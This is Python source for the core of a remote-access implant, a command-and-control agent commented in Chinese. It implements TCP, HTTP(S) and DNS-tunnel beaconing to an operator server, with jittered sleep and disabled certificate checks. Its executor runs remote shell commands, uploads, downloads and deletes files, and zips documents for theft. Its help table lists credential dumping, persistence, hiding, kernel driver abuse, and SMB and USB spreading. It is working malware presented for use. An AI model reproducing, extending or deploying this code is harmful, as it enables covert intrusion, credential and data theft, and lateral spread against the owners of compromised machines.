"""植入体主体。

设计目标（取各家之长）
    * Sliver 的多传输：同一份代码跑 TCP / HTTP(S) / DNS / P2P
    * Havoc 的轻量信令：任务轮询而不是常驻大包
    * CS Beacon 的 sleep+jitter：避免固定心跳被流量分析
    * 自研：会话密钥每次握手重算，静态私钥永不落地在目标机

命令集（cmd 字段）
    help       打印全部命令与用法
    shell      执行系统命令，流式回传
    ps         进程列表
    ls         列目录
    cd         切换工作目录（服务端侧记录）
    cat        读文件
    upload     上传文件到目标
    download   下载目标文件到 loot
    rm         删除文件
    mkdir      建目录
    sysinfo    系统信息
    env        环境变量
    screenshot 截屏（有 PIL 则截，否则报错）
    sleep      调整心跳
    persist    安装持久化（run/run_hklm/startup/schtask/service/cron/systemd/launchagent）
    unpersist  清除全部持久化痕迹
    hide       迁移到隐藏目录 + 隐藏属性 + 重装持久化
    spread     LAN 存活扫描（lan）/ SMB 横向（smb）/ U 盘监控（usb）
    packinfo   查看自身加壳信息
    socks_open 开一条转发流（由 stream 消息驱动）
    selfdestruct 自毁（清持久化 + 删自身）
    kill       结束进程
"""

import base64
import io
import json
import os
import platform
import random
import shutil
import socket
import struct
import subprocess
import sys
import tempfile
import threading
import time

from .. import __version__
from ..common.protocol import (Handshake, MSG_ERROR, MSG_PING,
                               MSG_POLL, MSG_PONG, MSG_REGISTER, MSG_REGISTER_ACK,
                               MSG_RELAY, MSG_RESULT, MSG_STREAM, MSG_TASK, FrameReader,
                               ProtocolError, derive_host_uid, derive_psk, envelope,
                               parse_envelope, session_id_for, session_id_for_host)
from ..common.purecrypto import AEADError
from . import ops

CHUNK = 48 * 1024

# TCP 读超时（秒）下限。真正的超时按 sleep 动态放大，见 _read_timeout()。
# 取 180 是因为常见 sleep 在 5~60s 区间，180s 相当于容忍连续 3 个心跳周期
# 完全没有任何入站字节，到这个程度连接基本可以判定已死（典型场景：
# 笔记本休眠唤醒后 NAT 表项已被回收，对端收不到也发不出，本端 recv 永远阻塞）。
READ_TIMEOUT = 180


def cfg_int(cfg, key, default):
    """从配置里取一个整数，取不到就用默认值。

    载荷的 cfg 是构建时按模板拼出来的，正常情况类型都对。但目标机上
    存在两种会把它搞坏的情况：一是运维手工改过嵌入的 JSON（把 port 写成
    字符串、把 sleep 写成 "30s"），二是 shell 脚本拼接时多带了空格或引号。
    裸 int() 遇到这些直接抛 ValueError，而这段代码跑在连接建立之前，
    一抛就是整个载荷起不来——目标机上什么日志都留不下，只能看到一个
    进程闪一下就没了。

    宁可退化成默认值上线，也不要因为一个字段格式不对彻底失联。
    """
    v = cfg.get(key, default)
    if isinstance(v, bool):
        return int(v)
    if isinstance(v, int):
        return v
    try:
        return int(str(v).strip())
    except (TypeError, ValueError):
        return int(default)


# 命令说明表。原来是整块静态字符串，`help <命令>` 只能按行做子串匹配，
# 想查一个命令得从几十行里翻。改成表之后一处定义两处用：
#   help          按分组渲染全量
#   help persist  只取那一条
# 字段: (分组, 用法, 说明, 例子)
CMD_HELP = [
    ("侦察", "sysinfo", "sysinfo", "主机名 / 用户 / 系统 / 网卡 / Python 版本", "sysinfo"),
    ("侦察", "ps", "ps", "进程列表", "ps"),
    ("侦察", "env", "env", "环境变量全量导出", "env"),
    ("侦察", "ls", "ls [path=<目录>]", "列目录", "ls C:\\Users"),
    ("侦察", "cat", "cat <文件>", "读文件", "cat C:\\Windows\\win.ini"),
    ("侦察", "download", "download <文件>", "把目标机文件拉回 loot", "download C:\\1.docx"),
    ("侦察", "grab", "grab patterns=<glob> [root=] [max_mb=50] [depth=6]",
     "按通配符批量打包成 zip 回传，分号分隔多个模式",
     "grab patterns=*.docx;*.xlsx root=C:\\Users"),
    ("侦察", "screenshot", "screenshot", "截屏（需 PIL）", "screenshot"),
    ("侦察", "pwd", "pwd", "显示当前工作目录", "pwd"),
    ("侦察", "help", "help [命令]", "命令参考；带命令名只看那一条", "help persist"),

    ("凭据", "loot", "loot [what=all|session|cred|dpapi|rdp|firefox] [session=] [dest=] [show=true]",
     "后渗透打包：会话劫持 / 凭据管理器 / DPAPI 主密钥 / RDP 历史 / Firefox 密码",
     "loot what=cred"),

    ("文件", "cd", "cd <目录>", "切换工作目录", "cd C:\\Windows\\Temp"),
    ("文件", "mkdir", "mkdir <目录>", "建目录", "mkdir C:\\ProgramData\\Logs"),
    ("文件", "rm", "rm <路径>", "删除文件或目录", "rm C:\\Windows\\Temp\\a.exe"),
    ("文件", "upload", "upload path=<目标> data=<base64>", "上传文件", "upload path=C:\\1.txt data=aGk="),

    ("执行", "shell", 'shell cmd="<命令行>" [timeout=]', "执行系统命令，输出流式回传",
     "shell whoami /all"),

    ("驻留与隐蔽", "persist", "persist method=<方式>",
     "装持久化：auto|run|run_hklm|startup|schtask|service|cron|systemd|launchagent",
     "persist auto"),
    ("驻留与隐蔽", "evtpersist",
     "evtpersist [action=add|del|list] [trigger=boot|logon|power|net|usb|rdp|timesync|crash|process|minute|hourly|daily|all]",
     "触发式驻留：事件型等系统出事才拉起，时间型（minute/hourly/daily）兜底保活",
     "evtpersist add trigger=minute"),
    ("驻留与隐蔽", "unpersist", "unpersist", "清除所有持久化痕迹", "unpersist"),
    ("驻留与隐蔽", "hide", "hide [dir=<目录>]",
     "迁移到隐藏目录，加 hidden+system 属性，重装持久化并删原文件", "hide"),
    ("驻留与隐蔽", "packinfo", "packinfo", "查看加壳 / 构建信息", "packinfo"),

    ("内核与驱动", "kernel",
     "kernel action=status|host|load|unload|dev|ppl|cb|mods [svc=] [sys=] [path=] [ioctl=] [proc=] [wipe=0|1]",
     "服务宿主伪装 / NtLoadDriver 加载驱动 / BYOVD 拿内核读写 / "
     "查卸 PPL / 摘内核回调。仅 C# 载荷支持，Python 版没有这一层",
     "kernel action=status"),

    ("传播", "spread", "spread mode=lan|usb|smb [host=] [user=] [pass=]",
     "lan 扫本机 /24；usb 监控 U 盘插入自动投放；smb 凭据复用横向", "spread lan"),

    ("控制", "sleep", "sleep sleep=<秒> jitter=<百分比>", "查看 / 调整心跳间隔", "sleep 30 40"),
    ("控制", "socks_open", "socks_open", "开转发流（由 stream 消息驱动）", "socks_open"),
    ("控制", "kill", "kill", "结束进程（保留持久化）", "kill"),
    ("控制", "selfdestruct", "selfdestruct", "自毁：清持久化 + 删自身 + 退出", "selfdestruct"),

    ("能力扩展", "packs", "packs", "列出已加载的能力包", "packs"),
    ("能力扩展", "extend", "extend action=list|load|unload name=<包名>",
     "运行时加载能力包，注入新命令（内存中，不落盘）", "extend action=list"),
]

# 能力包清单：基础版不带，extend 按需下发
PACK_DESC = [
    ("net", "端口扫描 / ARP / netstat / 路由表"),
    ("cred", "WiFi 密码 / cmdkey / 浏览器 Login Data"),
    ("av", "杀软列表 / 防火墙 / Defender 排除项"),
    ("ui", "消息框 / 打开 URL / 更换壁纸"),
    ("spread", "局域网扫描 / U 盘监控 / SMB 横向"),
    ("reg", "注册表读写删"),
    ("collect", "情报收集（主机/软件/自启动/服务/USB 历史/凭据线索）"),
]


def _render_help(topic=""):
    """把 CMD_HELP 渲染成文本。topic 非空时只返回那一条。"""
    topic = (topic or "").strip().lower()
    if topic:
        hit = [r for r in CMD_HELP if r[1] == topic]
        if not hit:
            # 精确没中，退一步做前缀/子串匹配，`help pers` 也能给结果
            hit = [r for r in CMD_HELP if r[1].startswith(topic)]
        if not hit:
            hit = [r for r in CMD_HELP if topic in r[1] or topic in r[3].lower()]
        if not hit:
            names = ", ".join(r[1] for r in CMD_HELP)
            return "没有 %r 这条命令。\n全部命令: %s\n" % (topic, names)
        out = []
        for g, name, usage, desc, ex in hit:
            out.append("%s  [%s]" % (name, g))
            out.append("  用法  %s" % usage)
            out.append("  说明  %s" % desc)
            if ex:
                out.append("  例子  %s" % ex)
            out.append("")
        return "\n".join(out)

    lines = ["倚天剑植入体 · 命令参考",
             "=" * 60,
             "参数一律 key=value，多参数空格分隔；位置参数可直接写。",
             "help <命令> 只看那一条。", ""]
    seen = []
    for g, name, usage, desc, ex in CMD_HELP:
        if g not in seen:
            if seen:
                lines.append("")
            lines.append("-- %s %s" % (g, "-" * max(0, 54 - len(g) * 2)))
            seen.append(g)
        # 用法短就同一行，长了换行缩进：长参数说明挤在一行会看不清
        if len(usage) <= 28:
            lines.append("  %-29s %s" % (usage, desc))
        else:
            lines.append("  %s" % usage)
            lines.append("  %-29s %s" % ("", desc))
    lines.append("")
    lines.append("-" * 60)
    lines.append("能力包（基础版不带，extend 按需下发，内存加载不落盘）：")
    for n, d in PACK_DESC:
        lines.append("  %-8s %s" % (n, d))
    lines.append("=" * 60)
    return "\n".join(lines) + "\n"


HELP_TEXT = _render_help()


# ============================================================ 传输基类 ====
class Transport:
    name = "base"

    def __init__(self, cfg, psk):
        self.cfg = cfg
        self.psk = psk
        self.channel = None
        self.session_id = ""
        self.build_id = base64.b64decode(cfg["build_id"])

    # 子类实现
    def connect(self):
        raise NotImplementedError

    def roundtrip(self, payload: bytes) -> list:
        raise NotImplementedError

    def close(self):
        pass

    # 公共：握手
    def do_handshake(self):
        raise NotImplementedError


# ------------------------------------------------------------ TCP 传输 ----
class TcpTransport(Transport):
    name = "tcp"

    def __init__(self, cfg, psk):
        super().__init__(cfg, psk)
        self.sock = None
        self.reader = FrameReader()
        self.send_lock = threading.Lock()

    def connect(self):
        host, port = self.cfg["host"], cfg_int(self.cfg, "port", 0)
        raw = socket.create_connection((host, port), timeout=20)
        # 关键：不要 settimeout(None)。
        #
        # 不能用 settimeout(None)。笔记本休眠时连接被 NAT/路由静默回收，
        # 内核 socket 仍是 ESTABLISHED，recv 既等不到数据也等不到 FIN，
        # 读线程永久卡死，表现为睡醒之后永不上线。
        #
        # 保留有界超时，超时抛 socket.timeout，读线程据此断开重连。
        # 值取 READ_TIMEOUT 并按心跳周期放大：sleep 越大允许静默越久，
        # 下限 READ_TIMEOUT，上限 900s。
        _sleep = cfg_int(self.cfg, "sleep", 5) or 5
        self._read_timeout = min(900, max(READ_TIMEOUT, _sleep * 3 + 60))
        raw.settimeout(self._read_timeout)
        try:
            # 打开 TCP keepalive：让内核帮忙探测半开连接，双保险。
            # Windows 默认 2 小时才探测，这里压到 30s 起探。
            raw.setsockopt(socket.SOL_SOCKET, socket.SO_KEEPALIVE, 1)
            if hasattr(socket, "SIO_KEEPALIVE_VALS"):
                raw.ioctl(socket.SIO_KEEPALIVE_VALS, (1, 30000, 10000))
            else:
                # POSIX：TCP_KEEPIDLE / TCP_KEEPINTVL / TCP_KEEPCNT
                for opt, val in (("TCP_KEEPIDLE", 30), ("TCP_KEEPINTVL", 10),
                                 ("TCP_KEEPCNT", 3)):
                    if hasattr(socket, opt):
                        raw.setsockopt(socket.IPPROTO_TCP, getattr(socket, opt), val)
        except OSError:
            pass
        if self.cfg.get("transport") == "https":
            # 延迟 import：ssl 会连带 _ssl.pyd 与证书包（约 1.5MB）。
            # tcp/http/dns 三种传输用不到它，没必要为它们付体积代价。
            import ssl as _ssl
            ctx = _ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = _ssl.CERT_NONE
            raw = ctx.wrap_socket(raw, server_hostname=host)
        self.sock = raw
        self.do_handshake()

    def do_handshake(self):
        from ..common.purecrypto import x25519_base
        server_pub = base64.b64decode(self.cfg["server_pub"])
        hello, c_priv, c_nonce, c_pub = Handshake.client_hello(
            server_pub, self.build_id, _host_uid())
        self.sock.sendall(hello)
        ack = self._recv_exact(Handshake.ACK_LEN)
        self.channel = Handshake.client_finish(
            server_pub, c_priv, c_nonce, c_pub, ack, self.psk,
            ver=Handshake.peek_version(hello))
        self.session_id = _client_sid(self.build_id)

    def _recv_exact(self, n):
        buf = b""
        while len(buf) < n:
            chunk = self.sock.recv(n - len(buf))
            if not chunk:
                raise ConnectionError("服务端关闭")
            buf += chunk
        return buf

    def send_frame(self, payload: bytes):
        with self.send_lock:
            self.sock.sendall(self.channel.seal(payload))

    def roundtrip(self, payload: bytes) -> list:
        self.send_frame(payload)
        out = []
        # 非阻塞读一轮：TCP 是推模式，这里返回空由主循环处理
        return out

    def read_loop(self, on_env):
        """阻塞读循环。必须把 socket.timeout 当成连接死亡处理。

        recv 不能永久阻塞（settimeout(None)）。休眠唤醒后对端已经不存在，
        recv 既不返回数据也不返回空（TCP 半开），线程永远卡在这一行，上层
        while 循环看不到 th.is_alive() 变 False，watchdog 也无从判断，结果
        是整机静默失联。超时即抛 ConnectionError，让外层走重连。
        """
        while True:
            try:
                data = self.sock.recv(65536)
            except socket.timeout:
                # 静默超时：这条连接上已经连续 _read_timeout 秒没有任何入站
                # 字节，正常心跳不可能这么静默，判定已死并交给外层重连。
                raise ConnectionError(
                    "读超时 %ds，连接疑似已死" % getattr(self, "_read_timeout", READ_TIMEOUT))
            except OSError as exc:
                raise ConnectionError("socket 错误: %r" % (exc,))
            if not data:
                raise ConnectionError("连接断开")
            for sealed in self.reader.feed(data):
                try:
                    pt = self.channel.open(sealed)
                    env = parse_envelope(pt)
                except (ProtocolError, AEADError):
                    continue
                try:
                    on_env(env)
                except Exception as exc:
                    # 单条信封处理失败不能拖垮整条连接
                    if self.cfg.get("debug"):
                        sys.stderr.write("[agent] on_env: %r\n" % (exc,))

    def close(self):
        try:
            self.sock.close()
        except Exception:
            pass


# ----------------------------------------------------------- HTTP 传输 ----
class HttpTransport(Transport):
    name = "http"

    def __init__(self, cfg, psk):
        super().__init__(cfg, psk)
        self.scheme = "https" if cfg.get("transport") == "https" else "http"
        self.host = cfg["host"]
        self.port = cfg_int(cfg, "port", 0)
        self.base = "%s://%s:%d" % (self.scheme, self.host, self.port)
        self.ua = cfg.get("user_agent") or (
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
            "(KHTML, like Gecko) Chrome/124.0 Safari/537.36")

    def _request(self, path, body=b"", headers=None):
        import http.client
        cls = http.client.HTTPSConnection if self.scheme == "https" else http.client.HTTPConnection
        kw = {}
        if self.scheme == "https":
            import ssl as _ssl
            ctx = _ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = _ssl.CERT_NONE
            kw["context"] = ctx
        # 超时按载荷大小分档。固定 20 秒会让 HTTP 轨的大文件回传必然失败：
        # 32MB 在 1Mbps 上行要 4 分钟以上，断掉后调用方只看到 status != 200
        # 并返回空表。小包仍用短超时，避免心跳被大传输拖住。
        n = len(body) if body else 0
        if n > 8 * 1024 * 1024:
            timeout = 600
        elif n > 1024 * 1024:
            timeout = 240
        elif n > 128 * 1024:
            timeout = 60
        else:
            timeout = 20
        conn = cls(self.host, self.port, timeout=timeout, **kw)
        h = {"User-Agent": self.ua, "Content-Type": "application/octet-stream"}
        if headers:
            h.update(headers)
        conn.request("POST", path, body=body, headers=h)
        resp = conn.getresponse()
        data = resp.read()
        status = resp.status
        conn.close()
        return status, data

    def do_handshake(self):
        server_pub = base64.b64decode(self.cfg["server_pub"])
        hello, c_priv, c_nonce, c_pub = Handshake.client_hello(
            server_pub, self.build_id, _host_uid())
        status, ack = self._request("/__yj_hs", hello)
        if status != 200:
            raise ConnectionError("握手 HTTP %d" % status)
        self.channel = Handshake.client_finish(
            server_pub, c_priv, c_nonce, c_pub, ack, self.psk,
            ver=Handshake.peek_version(hello))
        self.session_id = _client_sid(self.build_id)

    def roundtrip(self, payload: bytes) -> list:
        blob = self.channel.seal(payload)
        status, data = self._request(self.cfg.get("uri_poll", "/api/v1/status"),
                                     blob, {"X-Yj-Session": self.session_id})
        if status != 200 or not data:
            return []
        fr = FrameReader()
        out = []
        for sealed in fr.feed(data):
            try:
                out.append(parse_envelope(self.channel.open(sealed)))
            except (ProtocolError, AEADError):
                continue
        return out

    def connect(self):
        self.do_handshake()


# ------------------------------------------------------------ DNS 传输 ----
class DnsTransport(Transport):
    """DNS 隧道传输。

    上行：数据 base32 后切成 ≤32 字节的块，拼进查询名
          <sid>.<seq2hex>.<m|l>.<chunk1>.<chunk2>...<domain>
    下行：服务端用 TXT 记录回包，rdata = page(1) | more(1) | data
          若 more=1，再用 flag='p' 且 seq=页码 拉取后续页。

    刻意保持「一问一答」语义：DNS 场景没有连接概念，所有状态都在
    服务端按 sid 索引，客户端只需保证同一时刻只有一个在途查询。
    """

    name = "dns"
    CHUNK_CHARS = 48           # base32 字符数，必须是 8 的倍数（=30 字节）
    MAX_NAME_LEN = 240         # 留出余量，整名上限 253

    def __init__(self, cfg, psk):
        super().__init__(cfg, psk)
        self.domain = (cfg.get("dns_domain") or "cdn.example.com").lower().strip(".")
        self.resolver = cfg.get("resolver") or cfg.get("host") or "8.8.8.8"
        self.resolver_port = int(cfg.get("resolver_port") or 53)
        self.sid = _client_sid(self.build_id)
        self._lock = threading.Lock()

    # --------------------------------------------------------- 底层查询 --
    def _query_raw(self, qname, qtype=16):
        tid = struct.pack(">H", random.randint(0, 65535))
        header = tid + b"\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00"
        q = b""
        for label in qname.split("."):
            raw = label.encode("latin-1")[:63]
            q += bytes([len(raw)]) + raw
        q += b"\x00" + struct.pack(">HH", qtype, 1)
        pkt = header + q
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.settimeout(8)
        try:
            s.sendto(pkt, (self.resolver, self.resolver_port))
            data, _ = s.recvfrom(4096)
        finally:
            s.close()
        return self._parse_txt(data)

    @staticmethod
    def _parse_txt(data):
        """返回 [(page, more, chunk), ...]，按记录顺序。"""
        if len(data) < 12:
            return []
        ancount = struct.unpack(">H", data[6:8])[0]
        if not ancount:
            return []
        i = 12
        # 跳过 question 段
        qd = struct.unpack(">H", data[4:6])[0]
        for _ in range(qd):
            while i < len(data) and data[i] != 0:
                i += 1 + data[i]
            i += 1 + 4
        out = []
        for _ in range(ancount):
            if i + 10 > len(data):
                break
            if data[i] & 0xC0:
                i += 2
            else:
                while i < len(data) and data[i] != 0:
                    i += 1 + data[i]
                i += 1
            if i + 10 > len(data):
                break
            rtype, rclass, ttl, rdlen = struct.unpack(">HHIH", data[i:i + 10])
            i += 10
            rdata = data[i:i + rdlen]
            i += rdlen
            if rtype == 16 and len(rdata) >= 2:
                out.append((rdata[0], bool(rdata[1]), rdata[2:]))
        return out

    # --------------------------------------------------------- 分块上行 --
    def _send_blob(self, blob, prefix_flag=None):
        b32 = base64.b32encode(blob).decode("ascii").lower().rstrip("=")
        chunks = [b32[i:i + self.CHUNK_CHARS]
                  for i in range(0, len(b32), self.CHUNK_CHARS)] or [""]
        results = []
        for idx, ch in enumerate(chunks):
            flag = prefix_flag or ("l" if idx == len(chunks) - 1 else "m")
            qname = "%s.%02x.%s.%s.%s" % (
                self.sid, idx & 0xFF, flag, ch or "x", self.domain)
            results.extend(self._query_raw(qname))
        return results

    @staticmethod
    def _assemble(records, page=0):
        data = b"".join(ch for (p, m, ch) in records if p == page)
        more = any(m for (p, m, ch) in records if p == page)
        return data, more

    def _fetch_pages(self, first_records):
        data, more = self._assemble(first_records, 0)
        page = 1
        while more and page < 16:
            recs = self._query_raw("%s.%02x.p.x.%s" % (self.sid, page, self.domain))
            if not recs:
                break
            part, more = self._assemble(recs, page)
            data += part
            page += 1
        return data

    # ------------------------------------------------------------ 公共接口 --
    def connect(self):
        server_pub = base64.b64decode(self.cfg["server_pub"])
        hello, c_priv, c_nonce, c_pub = Handshake.client_hello(
            server_pub, self.build_id, _host_uid())
        self.session_id = self.sid
        recs = self._send_blob(hello)
        ack = self._fetch_pages(recs)
        if len(ack) != Handshake.ACK_LEN:
            raise ConnectionError("DNS 握手失败（ACK %d 字节）" % len(ack))
        self.channel = Handshake.client_finish(
            server_pub, c_priv, c_nonce, c_pub, ack, self.psk,
            ver=Handshake.peek_version(hello))

    def roundtrip(self, payload: bytes) -> list:
        with self._lock:
            sealed = self.channel.seal(payload)
            recs = self._send_blob(sealed)
            data = self._fetch_pages(recs)
        if not data:
            return []
        out = []
        for sealed_in in FrameReader().feed(data):
            try:
                out.append(parse_envelope(self.channel.open(sealed_in)))
            except (ProtocolError, AEADError):
                continue
        return out

    def close(self):
        pass


# ============================================================== 执行器 ====
class Executor:
    def __init__(self, cfg):
        self.cfg = cfg
        self.cwd = os.getcwd()
        self.streams = {}
        self.packs = {}          # 已加载能力包: name -> {"ns": dict, "cmds": [...]}

    # --------------------------------------------------------- 命令分派 --
    def run(self, cmd, args, emit):
        fn = getattr(self, "_cmd_" + cmd, None)
        if fn is None:
            # kernel 是 C# 载荷独有的。Python 版没有 Win32 API 那一层，
            # 报「未知命令」会让人以为是版本旧了，其实是架构上就没有。
            if cmd == "kernel":
                emit(("kernel 只有 C# 载荷有。Python 版走的是纯标准库，"
                      "没有 Win32 API 和驱动加载能力。\n"
                      "要用内核层功能，构建时选 cs 语言重新生成载荷。").encode(),
                     eof=True, status=3)
                return
            # 基础版只带核心命令；其余能力靠 extend 运行时注入。
            # 找不到时给出明确指引，而不是一句「未知命令」。
            hint = ""
            loaded = sorted(self.packs)
            if loaded:
                hint = "（已加载能力包: %s）" % ", ".join(loaded)
            else:
                hint = "（提示: 用 extend load=<包名> 扩展能力，packs 查看可用包）"
            emit(("未知命令: %s %s" % (cmd, hint)).encode(), eof=True, status=3)
            return
        try:
            fn(args, emit)
        except Exception as exc:
            emit(("错误: %s: %s" % (type(exc).__name__, exc)).encode(),
                 eof=True, status=3)

    # ------------------------------------------------------------- shell --
    def _cmd_shell(self, args, emit):
        line = args.get("cmd", "")
        if not line:
            emit(b"", eof=True)
            return
        timeout = int(args.get("timeout", 0) or 0)
        shell_exe = None
        if os.name == "nt":
            shell_exe = os.environ.get("COMSPEC", "cmd.exe")
            argv = [shell_exe, "/c", line]
        else:
            argv = ["/bin/sh", "-c", line]
        try:
            p = subprocess.Popen(argv, stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                                 cwd=self.cwd, bufsize=0)
        except Exception as exc:
            emit(("启动失败: %s" % exc).encode(), eof=True, status=3)
            return
        self._pump(p, emit, timeout)
        emit(b"", eof=True, status=0)

    def _pump(self, p, emit, timeout=0):
        start = time.time()
        while True:
            chunk = p.stdout.read(4096)
            if chunk:
                emit(chunk)
            else:
                if p.poll() is not None:
                    break
                time.sleep(0.05)
            if timeout and time.time() - start > timeout:
                try:
                    p.kill()
                except Exception:
                    pass
                emit("\n[超时终止]\n".encode())
                break

    # ---------------------------------------------------------- 文件系统 --
    def _cmd_ls(self, args, emit):
        path = args.get("path") or self.cwd
        lines = []
        try:
            for name in sorted(os.listdir(path)):
                fp = os.path.join(path, name)
                try:
                    st = os.stat(fp)
                    kind = "d" if os.path.isdir(fp) else "-"
                    lines.append("%s %10d %s  %s" %
                                 (kind, st.st_size,
                                  time.strftime("%Y-%m-%d %H:%M", time.localtime(st.st_mtime)),
                                  name))
                except OSError:
                    lines.append("?  ?  %s" % name)
        except Exception as exc:
            emit(("ls 失败: %s" % exc).encode(), eof=True, status=3)
            return
        emit(("\n".join(lines) + "\n").encode(), eof=True)

    def _cmd_pwd(self, args, emit):
        """回报当前工作目录。

        网页控制台的文件面板靠它把「.」换成绝对路径，否则面包屑
        只能显示一个点，操作员看不出自己在哪。
        """
        emit(self.cwd.encode("utf-8", "replace"), eof=True)

    def _cmd_cd(self, args, emit):
        path = args.get("path") or "."
        try:
            os.chdir(os.path.expanduser(path))
            self.cwd = os.getcwd()
            emit(self.cwd.encode(), eof=True)
        except Exception as exc:
            emit(("cd 失败: %s" % exc).encode(), eof=True, status=3)

    def _cmd_cat(self, args, emit):
        path = args.get("path")
        try:
            with open(path, "rb") as fh:
                while True:
                    chunk = fh.read(CHUNK)
                    if not chunk:
                        break
                    emit(chunk)
            emit(b"", eof=True)
        except Exception as exc:
            emit(("读取失败: %s" % exc).encode(), eof=True, status=3)

    def _cmd_upload(self, args, emit):
        path = args.get("path")
        data = args.get("data", b"")
        if isinstance(data, str):
            data = data.encode("latin-1")
        try:
            os.makedirs(os.path.dirname(os.path.abspath(path)) or ".", exist_ok=True)
            with open(path, "wb") as fh:
                fh.write(data)
            emit(("已写入 %s (%d 字节)" % (path, len(data))).encode(), eof=True)
        except Exception as exc:
            emit(("上传失败: %s" % exc).encode(), eof=True, status=3)

    def _cmd_download(self, args, emit):
        path = args.get("path")
        try:
            total = os.path.getsize(path)
            emit(json.dumps({"name": os.path.basename(path), "size": total}).encode() + b"\n")
            with open(path, "rb") as fh:
                while True:
                    chunk = fh.read(CHUNK)
                    if not chunk:
                        break
                    emit(chunk)
            emit(b"", eof=True)
        except Exception as exc:
            emit(("下载失败: %s" % exc).encode(), eof=True, status=3)

    def _cmd_rm(self, args, emit):
        path = args.get("path")
        try:
            if os.path.isdir(path) and not os.path.islink(path):
                shutil.rmtree(path)
            else:
                os.remove(path)
            emit("已删除".encode(), eof=True)
        except Exception as exc:
            emit(("删除失败: %s" % exc).encode(), eof=True, status=3)

    def _cmd_mkdir(self, args, emit):
        try:
            os.makedirs(args.get("path"), exist_ok=True)
            emit("已创建".encode(), eof=True)
        except Exception as exc:
            emit(("创建失败: %s" % exc).encode(), eof=True, status=3)

    def _cmd_grab(self, args, emit):
        """按 glob 打包匹配文件成 zip，只回传 zip 路径。

        为什么不直接回传内容：一次 download 只能传一个文件，批量收集
        若逐个拉取，在 HTTP beacon 模式下每个文件都要等一个完整 sleep
        周期，几十个文件就是几十分钟。打包成单个 zip 后只需一次往返。

        args:
            patterns  分号分隔的 glob，如 "*.docx;*.xlsx;*.pdf"
            root      搜索根目录，默认当前工作目录
            max_mb    打包体积上限，默认 50
            depth     最大递归深度，默认 6
        """
        import fnmatch
        import zipfile
        import tempfile

        raw = str(args.get("patterns") or "*.txt;*.doc;*.docx;*.xls;*.xlsx;*.pdf")
        pats = [p.strip().lower() for p in raw.split(";") if p.strip()]
        root = args.get("root") or self.cwd
        max_bytes = int(float(args.get("max_mb") or 50) * 1048576)
        max_depth = int(args.get("depth") or 6)

        # 这些目录永远跳过：系统目录、包缓存、回收站，进去只会浪费时间
        skip_dirs = {
            "windows", "windows.old", "$recycle.bin", "system volume information",
            "node_modules", "__pycache__", ".git", "appdata\\local\\temp",
            "program files", "program files (x86)",
        }

        if not os.path.isdir(root):
            emit(("根目录不存在: %s" % root).encode(), eof=True, status=3)
            return

        base_depth = root.rstrip("\\/").count(os.sep)
        hits = []
        total = 0
        truncated = False

        for dirpath, dirnames, filenames in os.walk(root, onerror=lambda e: None):
            if truncated:
                break
            depth = dirpath.count(os.sep) - base_depth
            if depth >= max_depth:
                dirnames[:] = []
                continue
            # 就地裁剪，避免 os.walk 继续深入
            dirnames[:] = [d for d in dirnames
                           if d.lower() not in skip_dirs and not d.startswith(".")]
            for fn in filenames:
                low = fn.lower()
                if not any(fnmatch.fnmatch(low, p) for p in pats):
                    continue
                fp = os.path.join(dirpath, fn)
                try:
                    sz = os.path.getsize(fp)
                except OSError:
                    continue
                if sz == 0 or sz > 64 * 1048576:
                    continue          # 空文件无意义，超大文件单独 download
                if total + sz > max_bytes:
                    truncated = True
                    break
                hits.append((fp, sz))
                total += sz

        if not hits:
            emit(("未找到匹配 %s 的文件（root=%s）" % (raw, root)).encode(),
                 eof=True, status=3)
            return

        out = os.path.join(tempfile.gettempdir(),
                           "yj_grab_%d.zip" % int(time.time()))
        count = 0
        try:
            with zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED, compresslevel=6) as zf:
                for fp, _sz in hits:
                    # 用相对路径入包，保留目录结构，方便服务端还原现场
                    try:
                        arc = os.path.relpath(fp, root)
                    except ValueError:
                        arc = os.path.basename(fp)
                    try:
                        zf.write(fp, arc)
                        count += 1
                    except Exception:
                        continue
        except Exception as exc:
            emit(("打包失败: %s" % exc).encode(), eof=True, status=3)
            return

        packed = os.path.getsize(out)
        info = {
            "zip": out,
            "count": count,
            "bytes": packed,
            "scanned": len(hits),
            "truncated": truncated,
            "root": root,
            "patterns": raw,
        }
        emit((json.dumps(info, ensure_ascii=False) + "\n").encode(), eof=True)

    # ------------------------------------------------------------- 侦察 --
    def _cmd_ps(self, args, emit):
        lines = []
        try:
            if os.name == "nt":
                out = subprocess.check_output(["tasklist", "/fo", "csv", "/nh"],
                                              stderr=subprocess.DEVNULL)
                lines.append(out.decode("gbk", "replace"))
            else:
                out = subprocess.check_output(["ps", "aux"], stderr=subprocess.DEVNULL)
                lines.append(out.decode("utf-8", "replace"))
        except Exception:
            for pid in _iter_pids():
                lines.append("%d" % pid)
        emit("\n".join(lines).encode(), eof=True)

    def _cmd_sysinfo(self, args, emit):
        info = {
            "hostname": socket.gethostname(),
            "username": _username(),
            "os": platform.system() + " " + platform.release(),
            "arch": platform.machine(),
            "pid": os.getpid(),
            "python": sys.version.split()[0],
            "cwd": self.cwd,
            "ip": _primary_ip(),
            "cpu": platform.processor(),
        }
        emit(json.dumps(info, ensure_ascii=False, indent=2).encode(), eof=True)

    def _cmd_env(self, args, emit):
        emit(json.dumps(dict(os.environ), ensure_ascii=False, indent=2).encode(), eof=True)

    def _cmd_screenshot(self, args, emit):
        try:
            from PIL import ImageGrab
            img = ImageGrab.grab()
            buf = io.BytesIO()
            img.save(buf, format="PNG")
            emit(buf.getvalue(), eof=True)
        except Exception as exc:
            emit(("截屏不可用: %s" % exc).encode(), eof=True, status=3)

    # ------------------------------------------------------------- 控制 --
    def _cmd_help(self, args, emit):
        topic = (args.get("topic") or "").strip()
        emit(_render_help(topic).encode(), eof=True)

    def _cmd_sleep(self, args, emit):
        emit(json.dumps({"sleep": args.get("sleep", 5),
                         "jitter": args.get("jitter", 20)}).encode(), eof=True)

    def _cmd_selfdestruct(self, args, emit):
        try:
            report = ops.self_destruct(remove_self=bool(args.get("keep", False)) is False)
        except Exception as exc:
            report = ["自毁异常: %s" % exc]
        emit(("自毁完成:\n  " + "\n  ".join(report) + "\n").encode(), eof=True)
        threading.Timer(0.5, lambda: os._exit(0)).start()

